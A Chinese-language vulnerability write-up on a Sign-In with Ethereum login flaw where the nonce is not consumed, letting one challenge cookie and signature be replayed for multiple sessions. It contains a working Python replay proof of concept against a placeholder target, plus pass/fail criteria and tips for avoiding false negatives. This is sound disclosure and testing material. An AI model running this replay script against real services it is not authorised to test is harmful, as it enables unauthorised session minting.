# SIWE 登录 nonce 未一次性消费 → 同一 challenge + 签名重放换发多枚会话

> 归类：auth-validate control / replay（nonce not consumed）
> 影响：low —— 需同时握有 challenge cookie（HttpOnly，300s）与该次签名；价值在于一次登录可放大为多次会话，
> 且服务端无法感知重复使用，nonce 的反重放语义失效。

## 0. 前置条件

- 目标钱包登录接口为 SIWE 风格：
  - `GET  /api/customer/auth/challenge?address=<0x...>` → `{"data":{"message":"...Nonce: ...Issued At: ..."}}` + `Set-Cookie: <CHALLENGE_COOKIE>=<b64url>.<hmac>; Max-Age=300; HttpOnly; Secure`
  - `POST /api/customer/auth/login` body `{"address":"0x..","signature":"0x.."}` → `200` + `Set-Cookie: <SESSION_COOKIE>=<JWT>`
  - `GET  /api/customer/auth/me` 用于回读会话归属地址
  （cookie 名以实际站为准：本例为 `louis13_customer_challenge` / `louis13_customer_session`，换站从响应头或前端 bundle 现取）
- 自控一个 EVM 钱包：`pip install eth_account requests`，用 `Account.create()` 现场生成即可，不需要任何资金。
- 必须直连：`requests` 里 `Session.trust_env = False`（等价 `curl --noproxy '*'`）。走代理池常见 TLS EOF，会误判为不可利用。

## 1. 复现脚本

```python
#!/usr/bin/env python3
# 用法: python3 repro_siwe_replay.py https://<TARGET_HOST>
import sys, time, requests
from eth_account import Account
from eth_account.messages import encode_defunct

BASE = sys.argv[1].rstrip("/")
CHAL_CK = "<CHALLENGE_COOKIE>"   # 例: louis13_customer_challenge
SESS_CK = "<SESSION_COOKIE>"     # 例: louis13_customer_session

s = requests.Session()
s.trust_env = False              # 直连

# --- 1) 取题面 + 挑战 cookie（服务端下发 nonce，5 分钟时效） ---
acct = Account.create()
addr = acct.address
r = s.get(f"{BASE}/api/customer/auth/challenge",
          params={"address": addr}, timeout=15)
print("[challenge]", r.status_code, r.text[:300])
assert r.status_code == 200
msg = r.json()["data"]["message"]
assert addr.lower()[2:] in msg.lower()          # 题面里带地址
chal_cookie = s.cookies.get_dict()[CHAL_CK]     # 关键：立刻固化原值

# --- 2) EIP-191 personal_sign ---
sig = Account.sign_message(encode_defunct(text=msg), private_key=acct.key).signature.hex()
if not sig.startswith("0x"):
    sig = "0x" + sig
body = {"address": addr, "signature": sig}

# --- 3) 首次登录（正常路径） ---
r = requests.post(f"{BASE}/api/customer/auth/login", json=body,
                  cookies={CHAL_CK: chal_cookie}, timeout=15)
print("[login#1]", r.status_code, r.text)
sess = r.cookies.get_dict().get(SESS_CK) or r.cookies.get(SESS_CK)
print("  new session:", (sess or "")[:40])

# --- 4) 重放：同一 challenge cookie + 同一 signature，重复 N 次 ---
for i in range(2, 5):
    r = requests.post(f"{BASE}/api/customer/auth/login", json=body,
                      cookies={CHAL_CK: chal_cookie}, timeout=15)
    new_sess = r.cookies.get_dict().get(SESS_CK) or r.cookies.get(SESS_CK)
    print(f"[login#{i}]", r.status_code, r.text, "new_session=", (new_sess or "")[:40])
    if r.status_code == 200 and new_sess:
        me = requests.get(f"{BASE}/api/customer/auth/me",
                          cookies={SESS_CK: new_sess}, timeout=15)
        print("   /me ->", me.status_code, me.text)
    time.sleep(1)
```

## 2. 判据

| 观察 | 结论 |
|---|---|
| 第 2..N 次 POST 仍 `200`，且 `Set-Cookie` 给出**新的**会话值 | nonce 未被消费（本条实锤） |
| 用每个新会话调 `/me`（或任一登录后接口）均 `200`，回读地址 == 签名地址 | 新会话真实可用，非回显伪造 |
| 服务端在首次登录后返回 `Set-Cookie: <CHALLENGE_COOKIE>=; Max-Age=0` 且重放无 cookie 时 401 | 反重放正常，本漏洞不成立 |

**必带阴性对照**（证明不是「谁都能登」）：

1. 等待 > 300s 再用同一 cookie → 应 `401 CUSTOMER_CHALLENGE_INVALID`（时间窗有效）；
2. 把 body 里的 address 改成另一个地址 → 应 `401 CUSTOMER_CHALLENGE_INVALID`（cookie 与地址 HMAC 绑定）；
3. 用另一把私钥对同一 message 签名 → 应 `401 CUSTOMER_SIGNATURE_INVALID`（签名校验有效）。

三条都成立、同时重放仍 200，才能定性为「nonce 未一次性消费」这一设计缺陷，而不是「鉴权形同虚设」。

## 3. 失败时的常见原因

- **用 Session 直接重发**：requests 会自动把新下发的 challenge cookie 覆盖旧值，第二次请求等于拿全新 challenge 去登录，测不到重放。必须 dump 出原值，后续请求显式 `cookies={CHAL_CK: 原值}`（或用 `Cookie:` 头硬写）。
- **cookie 已过期**：challenge Max-Age 通常 300s，取题面到重放之间要快；调试耗时超过窗口就重新取一本，别拿过期样本下结论。
- **走了代理**：代理池/平台 mitmproxy 对该类 CloudFront 站常见 TLS EOF 或返回代理页，表现为 401/502 假阴性；一律直连。
- **cookie 域/路径限制**：手工构造 Cookie 头时不要漏 Secure/域匹配；用 requests 的 `cookies=` 参数比手拼 header 稳。
- **前端 JS 拼题面**：若 message 由前端模板生成且服务端不校验内容，重放结论仍成立，但要看服务端是否校验 domain/issued-at（本例服务端有校验，缺陷只在 nonce 消费）。
- **重放拿到的会话被前一次顶掉**：部分实现是单会话（新登录使旧 JWT 失效），此时「/me 用新值 200」仍成立；若用旧会话回读 401，不代表重放失败，只代表会话不共存 —— 记录清楚即可。